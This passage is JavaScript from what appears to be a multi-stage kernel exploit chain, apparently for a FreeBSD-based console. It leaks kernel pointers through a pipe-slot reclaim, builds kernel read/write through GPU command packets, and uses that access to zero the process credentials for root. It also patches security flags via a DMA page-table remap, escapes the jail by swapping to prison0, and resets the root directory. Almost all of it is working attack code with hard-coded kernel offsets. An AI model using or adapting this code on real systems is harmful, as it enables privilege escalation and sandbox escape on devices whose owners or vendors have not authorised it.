            dv2.setUint32(0x14000 + 0x2c, 1, true);
            const s = String(txt).slice(0, 80);
            for (let i = 0; i < s.length; i++) stage_raw[0x14000 + 0x2d + i] = s.charCodeAt(i) & 0x7f;
          },
        });

      function* s4Program() {
        const info = {};
        krwInfo = info;
        const slide = pipe_ops - 0xffffffff8277f7d0n;
        const secAddr = 0xffffffff81c94064n + slide;
        const allprocAddr = 0xffffffff837c9ea0n + slide;
        const rootvnodeAddr = allprocAddr + 0x881670n;
        info.slide = '0x' + slide.toString(16);
        info.secAddr = '0x' + secAddr.toString(16);
        s4Snap('begin');
        if (!kr_read_ok || !kr_write_ok || (slide & 0xfffn) !== 0n) return 'STAGE4_FAIL_SLIDE';

        s4SlotB = BigInt(active_entry_va);
        s4SlotC = 0n;
        const ourPid = yield* s4SysVal(20, [0, 0, 0, 0, 0, 0], 3);
        const preGetuid = yield* s4SysVal(24, [0, 0, 0, 0, 0, 0], 3);
        info.ourPid = ourPid;
        info.preGetuid = preGetuid;
        s4Snap('pid=' + ourPid + ' uid=' + preGetuid);
        if (!(ourPid > 0 && ourPid < 0x100000)) return 'STAGE4_ABORT_BAD_PID';

        let bcOk = false;
        for (let st = 0; st < 3 && !bcOk; st++) {
          const sr = yield* s4ReadVer(
            pipe_buf,
            16,
            s4BufA,
            (b) => s4u64(b, 0) === pipe_buf + 0x200n && s4u64(b, 8) === pipe_ops,
          );
          bcOk = !!sr;
        }
        info.bcSelfTest = bcOk;
        s4Snap('selftest ok=' + bcOk);
        if (!bcOk) return 'STAGE4_ABORT_SELFTEST';

        let ourProc = 0n;
        const ph = yield* s4ReadVer(0xffffffff837c9e30n + slide, 16, s4BufA, (b) => {
          const m = s4u64(b, 0);
          return m > 0n && m < 0x100000n && (m & (m + 1n)) === 0n && isKptr(s4u64(b, 8));
        });
        if (ph) {
          const pMask = s4u64(ph.bytes, 0),
            phash = s4u64(ph.bytes, 8);
          const bucket = BigInt.asUintN(64, phash + (BigInt(ourPid) & pMask) * 8n);
          const bk = yield* s4ReadVer(bucket, 8, s4BufA);
          let cp = bk ? s4u64(bk.bytes, 0) : 0n;
          for (let st = 0; st < 10 && isKptr(cp) && !isKptr(ourProc); st++) {
            const prB = yield* s4ReadVer(cp + 0xb8n, 16, s4BufA);
            if (!prB) break;
            if (s4u32(prB.bytes, 4) === ourPid) {
              ourProc = cp;
              break;
            }
            const nx = s4u64(prB.bytes, 8);
            if (!isKptr(nx) || nx === cp) break;
            cp = nx;
          }
        }
        if (!isKptr(ourProc)) {
          const ah = yield* s4ReadVer(allprocAddr, 8, s4BufA, (b) => isKptr(s4u64(b, 0)));
          let curPtr = ah ? s4u64(ah.bytes, 0) : 0n;
          for (let st = 0; st < 55 && isKptr(curPtr) && !isKptr(ourProc); st++) {
            const pb = yield* s4ReadVer(curPtr, 0x208, s4BufA, (b) => {
              const ph2 = s4u32(b, 0xbc),
                nx2 = s4u64(b, 0);
              return ph2 < 0x100000 && (isKptr(nx2) || nx2 === 0n);
            });
            if (!pb) break;
            if (s4u32(pb.bytes, 0xbc) === ourPid) {
              ourProc = curPtr;
              break;
            }
            const nx = s4u64(pb.bytes, 0);
            if (!isKptr(nx) || nx === curPtr) break;
            curPtr = nx;
          }
        }
        info.ourProc = '0x' + ourProc.toString(16);
        s4Snap('ourProc found');
        if (!isKptr(ourProc)) return 'STAGE4_ABORT_PROC_NOT_FOUND';

        const procInfoR = yield* s4ReadVer(
          ourProc + 0x40n,
          0x1d0,
          s4BufA,
          (b) => isKptr(s4u64(b, 0)) && isKptr(s4u64(b, 8)),
        );
        if (!procInfoR) return 'STAGE4_ABORT_PROC_READ';
        const ourUcred = s4u64(procInfoR.bytes, 0),
          ourFdDesc = s4u64(procInfoR.bytes, 8),
          ourVmspace = s4u64(procInfoR.bytes, 0x1c0);
        ourUcredGlobal = ourUcred;
        info.ourUcred = '0x' + ourUcred.toString(16);
        info.vmspace = '0x' + ourVmspace.toString(16);

        const ucPreR = yield* s4ReadVer(
          ourUcred,
          0x88,
          s4BufA,
          (b) =>
            s4u32(b, 4) === preGetuid &&
            s4u32(b, 0x10) > 0 &&
            s4u32(b, 0x10) < 1024 &&
            isKptr(s4u64(b, 0x30)),
        );
        s4Snap('ucPreR ok=' + !!ucPreR);
        if (!ucPreR) return 'STAGE4_ABORT_UCRED_VERIFY';
        const origPrison = s4u64(ucPreR.bytes, 0x30);
        info.origPrison = '0x' + origPrison.toString(16);

        let rootPatchOk = true;
        rootPatchOk = (yield* s4WriteVer(ourUcred + 4n, new Uint8Array(12))) && rootPatchOk;
        rootPatchOk = (yield* s4WriteVer(ourUcred + 0x14n, new Uint8Array(8))) && rootPatchOk;
        const ucPostR = yield* s4ReadVer(ourUcred + 4n, 0x84, s4BufA);
        const uidAfter = yield* s4SysVal(24, [0, 0, 0, 0, 0, 0], 3);
        const euidAfter = yield* s4SysVal(25, [0, 0, 0, 0, 0, 0], 3);
        const rbUid = ucPostR ? s4u32(ucPostR.bytes, 0) : -1;
        s4RootOk = rootPatchOk && rbUid === 0 && uidAfter === 0 && euidAfter === 0;
        info.rbUid = rbUid;
        info.getuid = uidAfter;
        info.geteuid = euidAfter;
        note(`S4 root rbUid=${rbUid} getuid=${uidAfter} geteuid=${euidAfter} rootOk=${s4RootOk}`);
        s4Snap('after root ok=' + s4RootOk);

        const pageOff = Number(secAddr & 0xfffn);
        const sfPageR = yield* s4ReadVer(secAddr & ~0xfffn, 0x1000, s4SfPageBuf, (b) => {
          const v0 = s4u64(b, pageOff),
            v1 = s4u64(b, pageOff + 8);
          return (
            v0 !== 0n &&
            v0 !== 0x7777777777777777n &&
            v0 !== 0xffffffffffffffffn &&
            v1 !== 0x7777777777777777n
          );
        });
        if (!sfPageR) {
          info.sfErr = 'sf page read fail';
          s4Snap('sf page read failed');
        } else {
          const pageBytes = new Uint8Array(sfPageR.bytes);
          const pgDv = new DataView(pageBytes.buffer);
          const preSf = pgDv.getBigUint64(pageOff, true),
            preT = pgDv.getBigUint64(pageOff + 8, true);
          const preQa = pgDv.getBigUint64(pageOff + 0x24, true),
            preUt = pgDv.getBigUint64(pageOff + 0x88, true);
          info.preSf = '0x' + preSf.toString(16);
          info.preT = '0x' + preT.toString(16);
          const newSf = preSf | 0x14n,
            newT = (preT & ~0xff00n) | 0x8200n,
            newQa = preQa | (0x103n << 8n),
            newUt = preUt | (1n << 32n);
          pgDv.setBigUint64(pageOff + 0x00, newSf, true);
          pgDv.setBigUint64(pageOff + 8, newT, true);
          pgDv.setBigUint64(pageOff + 0x24, newQa, true);
          pgDv.setBigUint64(pageOff + 0x88, newUt, true);

          const pmR = yield* s4ReadVer(ourVmspace + 0x308n, 16, s4BufA);
          const pmPml4 = pmR ? s4u64(pmR.bytes, 0) : 0n,
            pmCr3 = pmR ? s4u64(pmR.bytes, 8) : 0n;
          const dmap = BigInt.asUintN(64, pmPml4 - pmCr3);
          info.pmPml4 = '0x' + pmPml4.toString(16);
          info.dmap = '0x' + dmap.toString(16);
          let secPhys = 0n;
          const pMask = 0x000ffffffffff000n,
            p2mMask = 0x000fffffffe00000n,
            p1gMask = 0x000fffffc0000000n;
          const idx4 = Number((secAddr >> 39n) & 0x1ffn),
            idx3 = Number((secAddr >> 30n) & 0x1ffn),
            idx2 = Number((secAddr >> 21n) & 0x1ffn),
            idx1 = Number((secAddr >> 12n) & 0x1ffn);
          const e4R = isKptr(pmPml4)
            ? yield* s4ReadVer(pmPml4 + BigInt(idx4 * 8), 8, s4BufA, (b) => (s4u64(b, 0) & 1n) !== 0n)
            : null;
          const e4 = e4R ? s4u64(e4R.bytes, 0) : 0n;
          const e3R = e4
            ? yield* s4ReadVer(
                dmap + (e4 & pMask) + BigInt(idx3 * 8),
                8,
                s4BufA,
                (b) => (s4u64(b, 0) & 1n) !== 0n,
              )
            : null;
          const e3 = e3R ? s4u64(e3R.bytes, 0) : 0n;
          if (e3 && (e3 & 0x80n) !== 0n) secPhys = (e3 & p1gMask) | (secAddr & 0x3fffffffn);
          else if (e3) {
            const e2R = yield* s4ReadVer(
              dmap + (e3 & pMask) + BigInt(idx2 * 8),
              8,
              s4BufA,
              (b) => (s4u64(b, 0) & 1n) !== 0n,
            );
            const e2 = e2R ? s4u64(e2R.bytes, 0) : 0n;
            if (e2 && (e2 & 0x80n) !== 0n) secPhys = (e2 & p2mMask) | (secAddr & 0x1fffffn);
            else if (e2) {
              const e1R = yield* s4ReadVer(
                dmap + (e2 & pMask) + BigInt(idx1 * 8),
                8,
                s4BufA,
                (b) => (s4u64(b, 0) & 1n) !== 0n,
              );
              const e1 = e1R ? s4u64(e1R.bytes, 0) : 0n;
              if (e1) secPhys = (e1 & pMask) | (secAddr & 0xfffn);
            }
          }
          info.sfPhys = '0x' + secPhys.toString(16);
          s4Snap('after cpu walk sfPhys=' + info.sfPhys);

          const s4CmdVaNum = cmd_va + 0x20000;
          const copyVa = BigInt(s4CmdVaNum);
          info.copyVa = '0x' + copyVa.toString(16);
          const gpPtrMask = 0x0000ffffffffffc0n,
            gpLeafMask = 0xfffffff000n;
          const goodP = (x) => x > 0n && x < 0x4000000000n;
          let leafAddr = 0n,
            origLeaf = 0n,
            chosenVmid = -1,
            chosenRoot = 0n;
          const vmOrder = [6, 5, 7, 4, 8, 3, 9, 2, 10, 1, 11, 12, 13, 14];
          const vmTried = [];
          for (let vi = 0; vi < vmOrder.length; vi++) {
            const vmc = vmOrder[vi];
            const rec = 0xffffffff83dea570n + slide + BigInt(vmc) * 0x100n;
            const recR = yield* s4ReadVer(rec + 0x30n, 16, s4BufA, (b) => isKptr(s4u64(b, 8)));
            const vr = recR ? s4u64(recR.bytes, 8) : 0n;
            vmTried.push(vmc + ':' + vr.toString(16));
            if (!isKptr(vr)) continue;
            const i39 = Number((copyVa >> 39n) & 0x1ffn),
              i30 = Number((copyVa >> 30n) & 0x1ffn),
              i21 = Number((copyVa >> 21n) & 0x1ffn),
              i8 = Number((copyVa >> 13n) & 0xffn);
            const e39R = yield* s4ReadVer(vr + BigInt(i39 * 8), 8, s4BufA, (b) => (s4u64(b, 0) & 1n) !== 0n);
            if (!e39R) continue;
            const p30 = s4u64(e39R.bytes, 0) & gpPtrMask;
            if (!goodP(p30)) continue;
            const e30R = yield* s4ReadVer(
              dmap + p30 + BigInt(i30 * 8),
              8,
              s4BufA,
              (b) => (s4u64(b, 0) & 1n) !== 0n,
            );
            if (!e30R) continue;
            const p21 = s4u64(e30R.bytes, 0) & gpPtrMask;
            if (!goodP(p21)) continue;
            const e21R = yield* s4ReadVer(
              dmap + p21 + BigInt(i21 * 8),
              8,
              s4BufA,
              (b) => (s4u64(b, 0) & 1n) !== 0n,
            );
            if (!e21R) continue;
            const lTbl = s4u64(e21R.bytes, 0) & gpPtrMask;
            if (!goodP(lTbl)) continue;
            const lA = dmap + lTbl + 0x800n + BigInt(i8 * 8);
            const lR = yield* s4ReadVer(
              lA,
              8,
              s4BufA,
              (b) => (s4u64(b, 0) & 1n) !== 0n && (s4u64(b, 0) & 0xfffffff000n) !== 0n,
            );
            if (lR) {
              leafAddr = lA;
              origLeaf = s4u64(lR.bytes, 0);
              chosenVmid = vmc;
              chosenRoot = vr;
              break;
            }
          }
          info.vmid = chosenVmid;
          info.vroot = '0x' + chosenRoot.toString(16);
          info.vmTried = vmTried.join(' | ');
          info.origLeaf = '0x' + origLeaf.toString(16);
          info.leafAddr = '0x' + leafAddr.toString(16);
          s4Snap('after gpu walk leaf=' + info.origLeaf + ' vmid=' + chosenVmid);

          if (origLeaf !== 0n && leafAddr !== 0n && secPhys !== 0n) {
            const newLeaf = (origLeaf & ~gpLeafMask) | (secPhys & gpLeafMask);
            const leafPatched = yield* s4WriteVer(leafAddr, s4qBytes([newLeaf]));
            info.leafPatched = leafPatched;
            s4Snap('leaf patched=' + leafPatched);
            if (leafPatched) {
              const dmaSrcVa = cmd_va + 0x18000;
              yield [
                jsTask(() => {
                  for (let i = 0; i < 0x1000; i++) stage_raw[s4SfPageBuf + i] = pageBytes[i];
                  return null;
                }),
              ];
              yield [
                batchTask([{ fn: ctxMemcpyAddr, args: [dmaSrcVa, stage.backing + s4SfPageBuf, 0x1000] }]),
              ];
              yield [s4DmaPageTask(dmaSrcVa, Number(copyVa), 0x1000)];
              s4Snap('after dma submit');
              const leafRestored = yield* s4WriteVer(leafAddr, s4qBytes([origLeaf]));
              info.leafRestored = leafRestored;
              const sfRb = yield* s4ReadVer(secAddr, 0x90, s4BufA);
              if (sfRb) {
                info.postSf = '0x' + s4u64(sfRb.bytes, 0).toString(16);
                s4SfOk =
                  s4u64(sfRb.bytes, 0) === newSf &&
                  s4u64(sfRb.bytes, 8) === newT &&
                  s4u64(sfRb.bytes, 0x24) === newQa &&
                  s4u64(sfRb.bytes, 0x88) === newUt;
              }
              s4Snap('after sf verify ok=' + s4SfOk);
            }
          }
        }

        let prison0Use = 0n;
        const origPrInfo = yield* s4ReadVer(origPrison + 0x10n, 8, s4BufA);
        info.origPrId = origPrInfo ? s4u32(origPrInfo.bytes, 0) : -1;
        info.origPrRef = origPrInfo ? s4u32(origPrInfo.bytes, 4) : -1;
        if (
          origPrInfo &&
          s4u32(origPrInfo.bytes, 0) === 0 &&
          s4u32(origPrInfo.bytes, 4) > 0 &&
          s4u32(origPrInfo.bytes, 4) < 0x100000
        ) {
          prison0Use = origPrison;
        } else {
          const p0Cand = 0xffffffff82e36fe0n + slide;
          const prR = yield* s4ReadVer(p0Cand + 0x10n, 8, s4BufA);
          if (prR && s4u32(prR.bytes, 0) === 0 && s4u32(prR.bytes, 4) > 0 && s4u32(prR.bytes, 4) < 0x100000)
            prison0Use = p0Cand;
        }
        info.prison0Use = '0x' + prison0Use.toString(16);
        s4Snap('prison0Use computed');
        let prisonOk = false;
        if (prison0Use && prison0Use === origPrison) prisonOk = true;
        else if (prison0Use) prisonOk = yield* s4WriteVer(ourUcred + 0x30n, s4qBytes([prison0Use]));
        s4Snap('cr_prison done ok=' + prisonOk);

        const loaderOk = true;
        let fdRootOk = false;
        const rvR = yield* s4ReadVer(rootvnodeAddr, 8, s4BufA, (b) => isKptr(s4u64(b, 0)));
        const rootvp = rvR ? s4u64(rvR.bytes, 0) : 0n;
        info.rootvp = '0x' + rootvp.toString(16);
        if (isKptr(rootvp) && isKptr(ourFdDesc)) {
          const fdPre = yield* s4ReadVer(ourFdDesc + 0x10n, 16, s4BufA);
          info.fdRdirPre = fdPre ? s4u64(fdPre.bytes, 0).toString(16) : null;
          if (fdPre) fdRootOk = yield* s4WriteVer(ourFdDesc + 0x10n, s4qBytes([rootvp, rootvp]));
        }
        s4Snap('fd root done ok=' + fdRootOk);
        const rbPrisonR = yield* s4ReadVer(ourUcred + 0x30n, 8, s4BufA);
        const rbPrison = rbPrisonR ? s4u64(rbPrisonR.bytes, 0) : 0n;
        s4SbOk = prisonOk && fdRootOk && (prison0Use === 0n || rbPrison === prison0Use);
        info.prisonOk = prisonOk;
        info.loaderOk = loaderOk;
        info.fdRootOk = fdRootOk;
        info.rbPrison = '0x' + rbPrison.toString(16);
        info.rootOk = s4RootOk;
        info.sfOk = s4SfOk;
        info.sbOk = s4SbOk;
        note(`S4 sandbox prisonOk=${prisonOk} fdOk=${fdRootOk} sbOk=${s4SbOk}`);

        let stage4Label =
          s4RootOk && s4SfOk && s4SbOk
            ? 'STAGE4_ROOT_DEBUG_SB_OK'
            : `STAGE4_PARTIAL_R${s4RootOk ? 1 : 0}_S${s4SfOk ? 1 : 0}_B${s4SbOk ? 1 : 0}`;
        info.stage4Verdict = stage4Label;
        let s5Ok = false;
        if (s4RootOk) s5Ok = yield* s5Program(info);
        info.s5JitshmOk = s5Ok;
        let s6Ok = false;
        if (s4RootOk && s5Ok) s6Ok = yield* s6Program(info);
        info.s6ServerOk = s6Ok;
        if (s4RootOk && s4SfOk && s4SbOk && s5Ok && s6Ok) return 'STAGE6_ELFSERVER_OK';
        if (s4RootOk && s4SfOk && s4SbOk && s5Ok) return 'STAGE6_PARTIAL_S5_OK';
        if (s4RootOk && s4SfOk && s4SbOk && s5Ok === false) return 'STAGE4_OK_S5_FAIL_J0';
        return stage4Label;
      }

      const buildRwVerifyTasks = () => {
        const out = [];

        out.push(...krw_krreadtasks(pipe_buf, 0x40, 0x15400));
        out.push(
          jsTask(() => {
            const q0 = q64at(0x15400),
              q1 = q64at(0x15408);
            const exp0 = pipe_buf + 0x200n;
            read_test_q = q0;
            kr_read_ok = q0 === exp0 && q1 === pipe_ops;
            note(
              `krReadOk=${kr_read_ok} rdRv=${last_read_rv} got0=0x${q0.toString(16)} exp0=0x${exp0.toString(16)} got1=0x${q1.toString(16)}`,
            );
            return null;
          }),
        );

        const writeTarget = pipe_buf + 0x3000n;
        out.push(
          jsTask(() => {
            for (let i = 0; i < 0x40; i++) stage_raw[0x15700 + i] = 0;
            for (let k = 0; k < 8; k++) putQ(0x15700 + k * 8, 0xdeadbeefcafebaben);
            return null;
          }),
        );
        out.push(...krw_krwritetasks(writeTarget, 0x15700, 0x40));
        out.push(...krw_krreadtasks(writeTarget, 0x40, 0x15500));
        out.push(
          sysTask(
            24,
            [0, 0, 0, 0, 0, 0],
            (t) => {
              uid_after = Number(t.result & 0xffffffffn);
            },
            null,
            false,
          ),
        );
        out.push(...krw_krreadtasks(pipe_cred, 0x40, 0x15600));
        out.push(
          jsTask(() => {
            kr_write_ok = true;
            for (let i = 0; i < 0x40; i += 8)
              if (q64at(0x15500 + i) !== 0xdeadbeefcafebaben) kr_write_ok = false;
            write_test_got = q64at(0x15500);
            ucred_uid = u32at(0x15600 + 4);
            cred_check_ok = kr_read_ok && uid_after >= 0 && ucred_uid === uid_after;
            note(
              `krWriteOk=${kr_write_ok} wrRv=${last_write_rv} rdBackRv=${last_read_rv} got0=0x${write_test_got.toString(16)} ucredUid=${ucred_uid} getuid=${uid_after} credCheckOk=${cred_check_ok}`,
            );
            dirty_slots = [];

            tasks.splice(
              task_index + 1,
              0,
              writeSlotVaTask(active_entry_va, active_sample_q0),
              makeDisarmTask(),
              makeReportTask(kr_read_ok && kr_write_ok ? 'KERNEL_RW_OK' : 'KRW_PARTIAL'),
            );

            return null;
          }),
        );
        return out;
      };
      const leakPtrStep = (pOrFn, cb, label) =>
        jsTask(() => {
          const P = typeof pOrFn === 'function' ? pOrFn() : pOrFn;
          tasks.splice(task_index + 1, 0, ...leakPtrRobustTasks(P, cb, label));
          return null;
        });
      const writeSlotVaTask = (va, valBig) => writeSlotFastTask(va, valBig);
      function p730WriteQwordsOps(pairs) {
        const cmdP = 0x600000000,
          cmdVa = cmd_va;
        for (let j = 0; j < pairs.length; j++) putQ(0x12000 + j * 8, BigInt(pairs[j].valBig));
        for (let j = 0; j < pairs.length; j++) {
          const o = 0x10000 + j * 0x1c,
            src = cmdVa + 0x10000 + j * 8,
            dst = Number(pairs[j].dstVa);
          putU32(o + 0x00, 0xc0055002);
          putU32(o + 0x04, 0x8c00c000);
          putU32(o + 0x08, src % 4294967296);
          putU32(o + 0x0c, Math.floor(src / 4294967296));
          putU32(o + 0x10, dst % 4294967296);
          putU32(o + 0x14, Math.floor(dst / 4294967296));
          putU32(o + 0x18, 8);
        }
        putU32(0x15900, 0xc0023f00);
        putU32(0x15904, cmdP % 4294967296);
        putU32(0x15908, Math.floor(cmdP / 4294967296));
        putU32(0x1590c, pairs.length * 7);
        putU32(0x15940, 0);
        putU32(0x15944, 1);
        putQ(0x15948, stage.backing + 0x15900);
        return [
          { fn: ctxMemcpyAddr, args: [cmdVa + 0x10000, stage.backing + 0x12000, pairs.length * 8] },
          { fn: ctxMemcpyAddr, args: [cmdP, stage.backing + 0x10000, pairs.length * 0x1c] },
          { sysno: 54, args: [gc_fd, 0xc0108102, stage.backing + 0x15940, 0, 0, 0] },
          { sysno: 240, args: [stage.backing + 0xda80, 0, 0, 0, 0, 0] },
        ];
      }
      function writeFastTasks(pairs) {
        const out = [];
        for (let i = 0; i < pairs.length; i += 150) {
          const sl = pairs.slice(i, i + 150);
          const t = batchTask([], {});
          t.pre = () => {
            t.ops = p730WriteQwordsOps(sl);
          };
          out.push(t);
        }
        return out;
      }
      function writeSlotFastTask(va, valBig) {
        return writeFastTasks([{ dstVa: Number(va), valBig: BigInt(valBig) }])[0];
      }
      function readQFastTask(srcVa, dstStageOff) {
        const t = batchTask([], {});
        t.pre = () => {
          const cmdP = 0x600000000,
            dst = cmd_va + 0x8000,
            src = Number(srcVa);
          const ws = [
            0xc0055002,
            0x8c00c000,
            src % 4294967296,
            Math.floor(src / 4294967296),
            dst % 4294967296,
            Math.floor(dst / 4294967296),
            8,
          ];
          for (let j = 0; j < 7; j++) putU32(0x10000 + j * 4, ws[j]);
          putU32(0x15900, 0xc0023f00);
          putU32(0x15904, cmdP % 4294967296);
          putU32(0x15908, Math.floor(cmdP / 4294967296));
          putU32(0x1590c, 7);
          putU32(0x15940, 0);
          putU32(0x15944, 1);
          putQ(0x15948, stage.backing + 0x15900);
          t.ops = [
            { fn: ctxMemcpyAddr, args: [cmdP, stage.backing + 0x10000, 0x1c] },
            { sysno: 54, args: [gc_fd, 0xc0108102, stage.backing + 0x15940, 0, 0, 0] },
            { sysno: 240, args: [stage.backing + 0xda80, 0, 0, 0, 0, 0] },
            { fn: ctxMemcpyAddr, args: [stage.backing + dstStageOff, dst, 8] },
          ];
        };
        return t;
      }
      const runFullP730Krw = () => {
        const VLEN = 128 * 0x4000;
        const cmdP = 0x600000000,
          dstP = 0x600010000,
          vVaP = 0x600d00000;
        let pvFd = -1,
          mlRv = -1,
          warmPat = 0;
        victim_va = vVaP;

        const makeBulkReadTask = () => {
          const bulkT = batchTask([], {});
          bulkT.pre = () => {
            for (let i = 0; i < 128; i++) {
              const o = 0x10000 + i * 0x1c,
                src = vVaP + i * 0x4000,
                dst = dstP + i * 0x4000;
              putU32(o + 0x00, 0xc0055002);
              putU32(o + 0x04, 0x8c00c000);
              putU32(o + 0x08, src % 4294967296);
              putU32(o + 0x0c, Math.floor(src / 4294967296));
              putU32(o + 0x10, dst % 4294967296);
              putU32(o + 0x14, Math.floor(dst / 4294967296));
              putU32(o + 0x18, 0x4000);
            }
            putU32(0x15900, 0xc0023f00);
            putU32(0x15904, cmdP % 4294967296);
            putU32(0x15908, Math.floor(cmdP / 4294967296));
            putU32(0x1590c, 128 * 7);
            putU32(0x15940, 0);
            putU32(0x15944, 1);
            putQ(0x15948, stage.backing + 0x15900);
            bulkT.ops = [
              { fn: ctxMemcpyAddr, args: [cmdP, stage.backing + 0x10000, 128 * 0x1c] },
              { sysno: 54, args: [gc_fd, 0xc0108102, stage.backing + 0x15940, 0, 0, 0] },
              { sysno: 240, args: [stage.backing + 0xda80, 0, 0, 0, 0, 0] },
            ];
          };
          return bulkT;
        };

        const bulkScanTasks = (onChunk) => {
          const seq = [makeBulkReadTask()];
          for (let b = 0; b < 128; b += 2) {
            const cT = batchTask([], {
              pre: () => {
                const n = Math.min(2, 128 - b);
                const ops = [];
                for (let j = 0; j < n; j++)
                  ops.push({
                    fn: ctxMemcpyAddr,
                    args: [stage.backing + 0xb000 + j * 0x4000, dstP + (b + j) * 0x4000, 0x4000],
                  });
                cT.ops = ops;
              },
              post: () => onChunk(b, 0xb000),
            });
            seq.push(cT);
          }
          return seq;
        };

        const buildLeak1Seq = () => {
          const seq = [];
          pipe_ops = 0n;
          pipe_cred = 0n;
          pipe_data = 0n;
          seq.push(
            leakPtrStep(
              pipe_fp + 8n,
              (p) => {
                pipe_ops = p;
              },
              'pipeOps',
            ),
          );
          seq.push(
            leakPtrStep(
              pipe_fp + 0x10n,
              (p) => {
                pipe_cred = p;
              },
              'fcred',
            ),
          );
          seq.push(
            leakPtrStep(
              pipe_fp,
              (p) => {
                pipe_data = p;
              },
              'rpipe',
            ),
          );
          seq.push(
            jsTask(() => {
              if (!isKptr(pipe_ops) || !isKptr(pipe_cred) || !isKptr(pipe_data)) {
                if (leak1_retry < 2) {
                  leak1_retry++;
                  note('LEAK1_BAD retry ' + leak1_retry);
                  tasks.splice(task_index + 1, 0, ...buildLeak1Seq());
                } else failEarly('LEAK1_BAD');
                return null;
              }
              rpipe_ptr = pipe_data;
              return null;
            }),
          );
          seq.push(
            leakPtrStep(
              () => pipe_data + 0xe8n,
              (p) => {
                pipe_pair = p;
              },
              'pipePair',
            ),
          );
          seq.push(
            leakPtrStep(
              () => rpipe_ptr + 0x10n,
              (p) => {
                pipe_buf = p;
              },
              'pipeBuf',
            ),
          );
          seq.push(
            jsTask(() => {
              note(
                `pipe summary ops=0x${pipe_ops.toString(16)} rpipe=0x${rpipe_ptr.toString(16)} buf=0x${pipe_buf.toString(16)} pair=0x${pipe_pair.toString(16)} cred=0x${pipe_cred.toString(16)}`,
              );
              if (!isKptr(pipe_pair) || !isKptr(pipe_buf)) {
                failEarly('LEAK2_BAD');
                return null;
              }
              pipe_write_count = 0;
              tasks.splice(task_index + 1, 0, ...buildRwVerifyTasks());
              return null;
            }),
          );
          return seq;
        };
        const startLeaksFromPipeR = () => {
          tasks.splice(task_index + 1, 0, ...buildLeak1Seq());
        };

        const afterReclaimStart = () => {
          scan_entries = [];
          const seen = new Set();
          let stPat41 = 0,
            stZero = 0,
            stKptr = 0,
            stTot = 0;
          const scanSeq = bulkScanTasks((bStart, stBase) => {
            const qn = 0x8000 / 8;
            for (let q = 0; q < qn; q++) {
              const vv = q64at(stBase + q * 8);
              stTot++;
              if (vv === 0x4141414141414141n) stPat41++;
              else if (vv === 0n) stZero++;
              if (isKptr(vv)) stKptr++;
            }
            for (let q = 0; q < qn - 2; q++) {
              const q8 = q64at(stBase + q * 8 + 8),
                q10 = q64at(stBase + q * 8 + 0x10);
              if (q8 !== 0x20007ffffffffffn || q10 !== 0x4000000001fffffn) continue;
              const q0 = q64at(stBase + q * 8);
              if (!isKptr(q0)) continue;
              const byteInV = bStart * 0x4000 + q * 8;
              const slotVa = vVaP + byteInV;
              if (seen.has(slotVa)) continue;
              seen.add(slotVa);
              scan_entries.push({ slotVa, co: byteInV, q0 });
            }
          });
          scanSeq.push(
            jsTask(() => {
              const qModeH = new Map();
              for (const e of scan_entries)
                qModeH.set(e.q0.toString(16), (qModeH.get(e.q0.toString(16)) || 0) + 1);
              let bestK = '0',
                bestN = 0;
              for (const [k, n] of qModeH)
                if (n > bestN) {
                  bestN = n;
                  bestK = k;
                }
              shm_q0 = BigInt('0x' + bestK);
              note(
                `P730 KRW PAY entries=${scan_entries.length} shmQ0=0x${shm_q0.toString(16)} stats pat41=${stPat41} zero=${stZero} kptr=${stKptr}/${stTot}`,
              );
              if (scan_entries.length < 16) {
                failEarly('RECLAIM_MISS');
                return null;
              }
              startPipeSlotFind();
              return null;
            }),
          );
          tasks.splice(task_index + 1, 0, ...scanSeq);
        };

        const startPipeSlotFind = () => {
          let pipePRfd = -1,
            pipePWfd = -1,
            pipeFlags = -1,
            pipeBaseFl = -1;
          const candFds = [];
          for (let i = 0; i < 24; i++) candFds.push(40 + i * 95);
          const paySet = new Set(scan_entries.map((e) => e.slotVa));

          const pipeB = batchTask([{ sysno: 687, args: [stage.backing + 0x15880, 0, 0, 0, 0, 0] }], {
            pre: () => {
              stage_view.setInt32(0x15880, -1, true);
              stage_view.setInt32(0x15884, -1, true);
            },
          });

          const tryCand = (ci) => {
            if (ci >= candFds.length) {
              failEarly('SLOT_CLOSE_MISS');
              return;
            }
            const fdi = candFds[ci];
            const zeroed = [];
            const closeB = batchTask([{ sysno: 6, args: [fdi, 0, 0, 0, 0, 0] }]);
            const scanT = bulkScanTasks((bStart, stBase) => {
              if (zeroed.length) return;
              const qn = 0x8000 / 8;
              for (let q = 0; q < qn; q++) {
                const byteInV = bStart * 0x4000 + q * 8;
                const sv = vVaP + byteInV;
                if (!paySet.has(sv)) continue;
                if (q64at(stBase + q * 8) === 0n) zeroed.push(sv);
              }
            });

            const restoreDup = batchTask([{ sysno: 41, args: [pipePRfd, 0, 0, 0, 0, 0] }]);
            const after = jsTask(() => {
              note(`closeCand ci=${ci} fd=${fdi} zeroedSlots=${zeroed.length}`);
              if (!zeroed.length) {
                tryCand(ci + 1);
                return null;
              }
              const slotVa = zeroed[0];

              tasks.splice(
                task_index + 1,
                0,
                readQFastTask(slotVa, 0x15480),
                jsTask(() => {
                  pipeFlags = -1;
                  return null;
                }),
                sysTask(
                  92,
                  [fdi, 3, 0],
                  (t) => {
                    if (t.ok) pipeFlags = Number(t.result & 0xffffffffn) >>> 0;
                  },
                  null,
                  false,
                  2,
                ),
                jsTask(() => {
                  const gotFp = q64at(0x15480);
                  note(
                    `slot verify fd=${fdi} slotVa=0x${slotVa.toString(16)} gotFp=0x${gotFp.toString(16)} fcntl=0x${pipeFlags.toString(16)}`,
                  );
                  if (pipeFlags === -1 || !isKptr(gotFp) || pipeFlags === 9 || pipeFlags !== pipeBaseFl) {
                    tryCand(ci + 1);
                    return null;
                  }
                  hit_fd = fdi;
                  hit_val = pipeFlags;
                  active_entry_va = slotVa;
                  active_sample_q0 = gotFp;
                  pipe_fp = gotFp;
                  pipe_rfd = pipePRfd;
                  pipe_wfd = pipePWfd;
                  pipe_target_fd = fdi;
                  note(
                    `ANCHOR_PROVEN fd=${hit_fd} slotVa=0x${slotVa.toString(16)} pipeFp=0x${pipe_fp.toString(16)}`,
                  );
                  startLeaksFromPipeR();
                  return null;
                }),
              );
              return null;
            });
            tasks.splice(task_index + 1, 0, closeB, ...scanT, restoreDup, after);
          };

          tasks.splice(
            task_index + 1,
            0,
            pipeB,
            jsTask(() => {
              pipePRfd = stage_view.getInt32(0x15880, true);
              pipePWfd = stage_view.getInt32(0x15884, true);
              if (pipePRfd <= 0 || pipePWfd <= 0 || pipePRfd >= 4090 || pipePWfd >= 4090) {
